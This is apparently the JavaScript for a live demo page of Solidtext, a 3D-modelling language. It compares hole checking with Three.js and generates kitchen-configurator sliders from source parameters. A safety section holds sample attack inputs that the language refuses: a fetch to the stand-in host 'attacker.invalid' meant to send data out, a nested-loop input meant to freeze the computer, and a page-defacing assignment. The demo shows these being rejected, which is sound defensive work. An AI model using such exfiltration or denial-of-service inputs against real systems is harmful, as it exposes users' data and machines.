import { compile } from '../reference/compiler/compiler.mjs';
import { build } from '../reference/runtime/scene.mjs';
import { View, cameraFor } from '../renderer/view.mjs';
import { patchParameters, affectedParts } from '../reference/interchange/parameter-editor.mjs';
import kitchenSource from '../examples/kitchen-configurator.solid';
import { AmbientLight, BufferGeometry, Color, DirectionalLight, ExtrudeGeometry, Mesh, MeshStandardMaterial, OrthographicCamera, Path, Scene, Shape, Vector2, WebGLRenderer } from 'three';

const TEXT = {
  sr: {
    skip: 'Preskoči na prvi prikaz', title: 'Hvata grešku pre nego što je nacrta',
    intro: 'Solidtext je mali jezik za 3D modele. Tri prikaza ispod rade uživo u tvom pregledaču: pomeraj, menjaj i pokušaj da ih pokvariš.',
    holeTitle: 'Otvor preko ivice', holeText: 'Ploča 100 × 60 × 10 mm i jedan otvor. Pomeraj otvor ka desnoj ivici i gledaj šta koji alat uradi.',
    position: 'Položaj otvora', radius: 'Poluprečnik', push: 'Gurni otvor preko ivice', fix: 'Primeni predlog',
    accepted: 'ispravno', refused: 'odbijeno', drawn: 'nacrtano', broken: 'nacrtano, bez upozorenja',
    kept: 'Poslednji ispravan model ostaje na ekranu.', good: 'Mreža je zatvorena, otvor prolazi kroz ploču.',
    crossing: 'Otvor prelazi ili dodiruje ivicu ploče.', outside: 'Centar otvora mora biti unutar ploče.', room: r => `Ovde staje poluprečnik do ${r} mm. Smanji otvor ili ga odmakni.`, none: 'Ovde nema mesta za otvor. Odmakni ga od ivice.',
    width: 'Širina dela', volume: 'Zapremina', open: 'Otvorene ivice mreže',
    kitchenTitle: 'Kuhinja iz nekoliko brojeva', kitchenText: 'Klizači nisu posebno programirani. Napravljeni su od parametara iz koda, a izmena menja samo jedan broj u njemu.',
    model: 'Model', source: 'Izvorni kod', parts: 'delova', units: 'Broj elemenata', unitWidth: 'Širina elementa', counter: 'Visina radne ploče', wallUnits: 'Viseći elementi', island: 'Ostrvo sa stolicama',
    start: 'Promeni nešto i vidi šta se pomerilo.', delta: (a, r, c, u) => `Dodato ${a}, uklonjeno ${r}, promenjeno ${c}, netaknuto ${u}.`,
    safeTitle: 'Tuđi kod ne može da napravi štetu', safeText: 'Model može da napiše kupac ili AI. Izaberi pokušaj napada ili upiši svoj. Solidtext ume samo da opiše oblik, pa sve drugo odbija.',
    tryOwn: 'Solidtext kod za probu', a0: 'Pošalji podatke', a1: 'Zaguši računar', a2: 'Izmeni stranicu', a3: 'Ispravan model',
    time: ms => `Provera je trajala ${ms} ms.`, made: n => `Model je ispravan, delova: ${n}.`, run: 'Pokreni kao JavaScript', waiting: 'nije pokrenuto', ran: 'izvršeno',
    target: 'Ovaj red pripada stranici, ne modelu.', hit: 'Ovaj red je upravo promenio kod modela.',
    fair: 'Three.js je odličan alat i ima mnogo više mogućnosti za izgled. Ovde poredimo samo ExtrudeGeometry iz verzije 0.188, koja ne proverava da li otvor staje u obris.',
    privacy: 'Stranica ne šalje i ne čuva podatke i ne koristi kolačiće.', license: 'Sadrži Three.js, licenca MIT, © three.js authors.',
    noGL: 'Ovaj pregledač ne podržava WebGL 2, pa slika nije prikazana. Provere ispod i dalje rade.', cg: 'Ploča sa otvorom u Solidtext', ct: 'Ista ploča u Three.js', ck: 'Kuhinja po izabranim merama'
  },
  en: {
    skip: 'Skip to the first demo', title: 'It catches the mistake before drawing it',
    intro: 'Solidtext is a small language for 3D models. The three demos below run live in your browser: move things, change them and try to break them.',
    holeTitle: 'A hole past the edge', holeText: 'A 100 × 60 × 10 mm plate with one hole. Move the hole toward the right edge and watch what each tool does.',
    position: 'Hole position', radius: 'Radius', push: 'Push the hole past the edge', fix: 'Apply the suggestion',
    accepted: 'valid', refused: 'refused', drawn: 'drawn', broken: 'drawn, no warning',
    kept: 'The last valid model stays on screen.', good: 'The mesh is closed and the hole goes through the plate.',
    crossing: 'The hole crosses or touches the edge of the plate.', outside: 'The center of the hole must be inside the plate.', room: r => `A radius of up to ${r} mm fits here. Shrink the hole or move it away.`, none: 'There is no room for a hole here. Move it away from the edge.',
    width: 'Part width', volume: 'Volume', open: 'Open mesh edges',
    kitchenTitle: 'A kitchen from a few numbers', kitchenText: 'Nobody programmed these sliders. They come from the parameters in the code, and each change edits one number in it.',
    model: 'Model', source: 'Source code', parts: 'parts', units: 'Number of units', unitWidth: 'Unit width', counter: 'Worktop height', wallUnits: 'Wall units', island: 'Island with stools',
    start: 'Change something and see what moved.', delta: (a, r, c, u) => `Added ${a}, removed ${r}, changed ${c}, untouched ${u}.`,
    safeTitle: 'Other people’s code can do no harm', safeText: 'A customer or an AI can write the model. Pick an attack or type your own. Solidtext can only describe shapes, so it refuses everything else.',
    tryOwn: 'Solidtext code to try', a0: 'Send data out', a1: 'Freeze the computer', a2: 'Change the page', a3: 'A valid model',
    time: ms => `The check took ${ms} ms.`, made: n => `The model is valid, parts: ${n}.`, run: 'Run it as JavaScript', waiting: 'not run', ran: 'executed',
    target: 'This line belongs to the page, not to the model.', hit: 'The model code has just changed this line.',
    fair: 'Three.js is an excellent tool and can do far more for appearance. This compares only ExtrudeGeometry from version 0.188, which does not check that a hole fits its outline.',
    privacy: 'This page sends and stores no data and uses no cookies.', license: 'Includes Three.js, MIT license, © three.js authors.',
    noGL: 'This browser has no WebGL 2, so the picture is missing. The checks below still work.', cg: 'Plate with a hole in Solidtext', ct: 'The same plate in Three.js', ck: 'Kitchen with the chosen dimensions'
  }
};
const $ = id => document.getElementById(id);
let lang = navigator.language?.toLowerCase().match(/^(sr|hr|bs|sh|me)/) ? 'sr' : 'en', t = TEXT[lang];
const number = (v, digits = 0) => v.toLocaleString(lang === 'sr' ? 'sr-Latn-RS' : 'en-US', { maximumFractionDigits: digits });
const node = (tag, text, cls) => { const e = document.createElement(tag); e.textContent = text; if (cls) e.className = cls; return e; };
const tag = (id, text, cls) => { $(id).textContent = text; $(id).className = 'tag ' + cls; };

function missing(canvas) { const p = node('p', t.noGL); p.style.padding = '14px'; p.dataset.nogl = ''; canvas.replaceWith(p); }
function makeView(id) { let v; try { v = new View($(id)); } catch { v = null; } if (!v?.ready) { missing($(id)); return null; } return v; }
function show(view, snapshot) { if (view) { view.adopt(view.stage(snapshot)); view.draw(snapshot, 0, null); } }
function orbit(canvas, camera, redraw) {
  let last = null;
  canvas.addEventListener('pointerdown', e => { last = [e.clientX, e.clientY]; canvas.setPointerCapture(e.pointerId); });
  canvas.addEventListener('pointermove', e => {
    if (!last) return;
    camera.yaw -= (e.clientX - last[0]) * 0.008;
    if (e.pointerType === 'mouse') camera.elevation = Math.max(0.1, Math.min(1.5, camera.elevation + (e.clientY - last[1]) * 0.008));
    last = [e.clientX, e.clientY]; redraw();
  });
  for (const type of ['pointerup', 'pointercancel']) canvas.addEventListener(type, () => { last = null; });
}

// 1. The same plate in both tools.
const plate = makeView('cg'), shared = { yaw: 0.55, elevation: 0.75, zoom: 1.05 };
let plateModel = null, three = null;
if (plate) plate.camera = shared;
try {
  const renderer = new WebGLRenderer({ canvas: $('ct'), antialias: true, alpha: true }), scene = new Scene(), sun = new DirectionalLight(0xffffff, 2.6);
  sun.position.set(-60, 120, 70);
  const mesh = new Mesh(new BufferGeometry(), new MeshStandardMaterial({ color: new Color('#8fb3c2'), roughness: 0.6 }));
  scene.add(new AmbientLight(0xffffff, 1.5), sun, mesh);
  three = { renderer, scene, mesh, camera: new OrthographicCamera() };
} catch { missing($('ct')); }

const source = (x, r) => `solidtext 0.5;\nscene Plate {\n  part plate = box(100mm, 10mm, 60mm) hole(${r}mm, ${x}mm, 0mm, 64) color #8fb3c2;\n}`;
function threePlate(x, r) {
  const shape = new Shape([[-50, -30], [50, -30], [50, 30], [-50, 30]].map(p => new Vector2(...p))), hole = new Path();
  hole.absarc(x, 0, r, 0, Math.PI * 2, true);
  shape.holes.push(hole);
  return new ExtrudeGeometry(shape, { depth: 10, bevelEnabled: false, curveSegments: 32 }).translate(0, 0, -5).rotateX(-Math.PI / 2);
}
function measure(geometry) {
  const p = geometry.attributes.position, at = i => [p.getX(i), p.getY(i), p.getZ(i)], key = i => at(i).map(v => Math.round(v * 1e3)).join(), edges = new Map();
  let volume = 0;
  for (let i = 0; i < p.count; i += 3) {
    const [a, b, c] = [at(i), at(i + 1), at(i + 2)];
    volume += (a[0] * (b[1] * c[2] - b[2] * c[1]) + a[1] * (b[2] * c[0] - b[0] * c[2]) + a[2] * (b[0] * c[1] - b[1] * c[0])) / 6;
    for (let j = 0; j < 3; j++) { const u = key(i + j), v = key(i + (j + 1) % 3); edges.set(u + '|' + v, (edges.get(u + '|' + v) ?? 0) + 1); }
  }
  let open = 0;
  for (const [name, n] of edges) { const [u, v] = name.split('|'); open += Math.max(0, n - (edges.get(v + '|' + u) ?? 0)); }
  geometry.computeBoundingBox();
  return { volume, open, width: geometry.boundingBox.max.x - geometry.boundingBox.min.x };
}
function drawPlates() {
  if (plate && plateModel) plate.draw(plateModel, 0, null);
  if (!three) return;
  const canvas = $('ct'), w = canvas.clientWidth, h = canvas.clientHeight;
  three.renderer.setPixelRatio(Math.min(devicePixelRatio || 1, 2)); three.renderer.setSize(w, h, false);
  const c = cameraFor([[-50, -5, -30], [50, 5, 30]], w / h, shared.yaw, shared.elevation, shared.zoom), k = three.camera;
  Object.assign(k, { left: -c.w, right: c.w, top: c.h, bottom: -c.h, near: 0.1, far: c.d * 2 });
  k.position.set(...c.center.map((v, i) => v + c.eye[i] * c.d)); k.up.set(...c.y); k.lookAt(...c.center); k.updateProjectionMatrix();
  three.renderer.render(three.scene, k);
}
function updatePlates() {
  const x = Number($('px').value), r = Number($('pr').value), out = $('gm');
  $('pxv').textContent = number(x, 1) + ' mm'; $('prv').textContent = number(r, 2) + ' mm';
  out.replaceChildren();
  try {
    plateModel = build(compile(source(x, r))); show(plate, plateModel);
    tag('gs', t.accepted, 'ok'); out.append(node('p', t.good, 'ok'));
  } catch (error) {
    tag('gs', t.refused, 'bad');
    out.append(node('p', x > 50 ? t.outside : t.crossing, 'bad'));
    if (x <= 50) out.append(node('p', error.fit?.radius ? t.room(number(error.fit.radius, 2)) : t.none));
    out.append(node('p', t.kept));
    if (error.fit?.radius >= 3) { const b = node('button', t.fix); b.type = 'button'; b.onclick = () => { $('pr').value = Math.floor(error.fit.radius * 10) / 10; updatePlates(); $('pr').focus(); }; out.append(b); }
  }
  const geometry = threePlate(x, r), m = measure(geometry), bad = m.open > 0;
  if (three) { three.mesh.geometry.dispose(); three.mesh.geometry = geometry; }
  tag('ts', bad ? t.broken : t.drawn, bad ? 'bad' : 'ok');
  $('tm').replaceChildren(...[[t.width, number(m.width, 1) + ' mm', m.width > 100.01], [t.volume, number(m.volume) + ' mm³', m.volume > 60000], [t.open, number(m.open), bad]]
    .flatMap(([name, value, wrong]) => [node('dt', name), node('dd', value, wrong ? 'bad' : '')]));
  drawPlates();
}
for (const id of ['px', 'pr']) $(id).addEventListener('input', updatePlates);
$('push').onclick = () => { $('px').value = 46; $('pr').value = 8; updatePlates(); };
for (const id of ['cg', 'ct']) if ($(id)) orbit($(id), shared, drawPlates);

// 2. Controls come from the parameters declared in the source.
const RANGES = { units: [1, 10, 1], unitWidth: [400, 900, 10], counter: [800, 1050, 10] };
const kitchen = makeView('ck');
let code = kitchenSource.replace(/\r\n?/g, '\n'), plan = compile(code), model = build(plan), changed = null, lastDelta = null;
if (kitchen) { kitchen.camera = { yaw: 0.5, elevation: 0.5, zoom: 1.1 }; orbit($('ck'), kitchen.camera, () => kitchen.draw(model, 0, null)); show(kitchen, model); }
function setParameter(name, value) {
  const before = plan, next = patchParameters(code, { [name]: value });
  try { model = build(next.plan); } catch { return; }
  code = next.source; plan = next.plan; changed = name; lastDelta = affectedParts(before, plan); show(kitchen, model); describeKitchen();
}
function describeKitchen() {
  tag('kn', plan.parts.length + ' ' + t.parts, 'ok');
  $('delta').textContent = lastDelta ? t.delta(lastDelta.added, lastDelta.removed, lastDelta.changed, lastDelta.unchanged) : t.start;
  const p = plan.params.find(q => q.name === changed), pre = $('code');
  if (!p) { pre.textContent = code; return; }
  const mark = node('mark', code.slice(p.start, p.end));
  pre.replaceChildren(code.slice(0, p.start), mark, code.slice(p.end));
}
function makeControls() {
  $('controls').replaceChildren(...plan.params.map(p => {
    const input = document.createElement('input'); input.id = 'p-' + p.name;
    const label = document.createElement('label'); label.htmlFor = input.id;
    if (p.kind === 'bool') {
      const row = node('div', '', 'check'); input.type = 'checkbox'; input.checked = p.value; label.textContent = t[p.name];
      input.onchange = () => setParameter(p.name, String(input.checked)); row.append(input, label); return row;
    }
    const row = node('div', '', 'field'), unit = p.kind === 'length' ? 'mm' : '', out = node('output', number(p.value) + (unit && ' ' + unit));
    const [min, max, step] = RANGES[p.name]; Object.assign(input, { type: 'range', min, max, step }); input.value = p.value;
    label.append(node('span', t[p.name]), out); out.htmlFor = input.id;
    input.oninput = () => { out.textContent = number(Number(input.value)) + (unit && ' ' + unit); setParameter(p.name, input.value + unit); };
    row.append(label, input); return row;
  }));
}

// 3. Untrusted source. The JavaScript sample only changes one line of this page.
const ATTACKS = [
  'solidtext 0.5;\nscene Steal {\n  let x = fetch("https://attacker.invalid");\n  part p = box(1mm, 1mm, 1mm) color #ffffff;\n}',
  'solidtext 0.5;\nscene Freeze {\n  repeat a(i, 256) {\n    repeat b(j, 256) {\n      repeat c(k, 256) {\n        part p = box(1mm, 1mm, 1mm) color #ffffff;\n      }\n    }\n  }\n}',
  'solidtext 0.5;\nscene Deface {\n  document.title = 1;\n  part p = box(1mm, 1mm, 1mm) color #ffffff;\n}',
  'solidtext 0.5;\nscene Fine {\n  repeat row(i, 5) {\n    part p = sphere(10mm, 32) color #c9852e\n      at(i * 25mm, 0mm, 0mm);\n  }\n}'
];
let attack = 0;
function checkSource() {
  const out = $('sm'), start = performance.now(); let lines, ok = false;
  try { const made = build(compile($('src').value)); ok = true; lines = [node('p', t.made(made.parts.length), 'ok')]; }
  catch (error) { lines = [node('p', `${error.line ?? 1}:${error.column ?? 1} ${error.message}`, 'bad')]; if (error.hint) lines.push(node('p', error.hint)); }
  lines.push(node('p', t.time(number(performance.now() - start, 1))));
  out.replaceChildren(...lines); tag('ss', ok ? t.accepted : t.refused, ok ? 'ok' : 'bad');
}
function choose(i) { attack = i; $('src').value = ATTACKS[i]; [...$('attacks').children].forEach((b, k) => b.setAttribute('aria-pressed', String(k === i))); checkSource(); }
function makeAttacks() { $('attacks').replaceChildren(...ATTACKS.map((_, i) => { const b = node('button', t['a' + i]); b.type = 'button'; b.setAttribute('aria-pressed', String(i === attack)); b.onclick = () => choose(i); return b; })); }
$('src').addEventListener('input', () => { attack = -1; for (const b of $('attacks').children) b.setAttribute('aria-pressed', 'false'); checkSource(); });
let executed = false;
const sample = () => `export function build(THREE) {\n  const line = document\n    .getElementById('target');\n  line.textContent =\n    ${JSON.stringify(t.hit)};\n  return new THREE.Group();\n}`;
function describeJS() { $('jcode').textContent = sample(); $('target').textContent = executed ? t.hit : t.target; $('target').className = executed ? 'bad' : ''; tag('js', executed ? t.ran : t.waiting, executed ? 'bad' : ''); }
$('run').onclick = () => { new Function('THREE', sample().replace('export ', '') + '\nbuild(THREE);')({ Group: class {} }); executed = true; describeJS(); };

function translate(next) {
  lang = next; t = TEXT[lang]; document.documentElement.lang = lang === 'sr' ? 'sr-Latn' : 'en'; document.title = 'Solidtext: ' + t.title;
  for (const e of document.querySelectorAll('[data-t]')) e.textContent = t[e.dataset.t];
  for (const e of document.querySelectorAll('[data-nogl]')) e.textContent = t.noGL;
  for (const b of document.querySelectorAll('[data-lang]')) b.setAttribute('aria-pressed', String(b.dataset.lang === lang));
  for (const id of ['cg', 'ct', 'ck']) $(id)?.setAttribute('aria-label', t[id]);
  makeControls(); makeAttacks(); updatePlates(); describeKitchen(); checkSource(); describeJS();
}
for (const b of document.querySelectorAll('[data-lang]')) b.onclick = () => translate(b.dataset.lang);
$('src').value = ATTACKS[0];
translate(lang);
new ResizeObserver(() => { drawPlates(); kitchen?.draw(model, 0, null); }).observe(document.querySelector('main'));
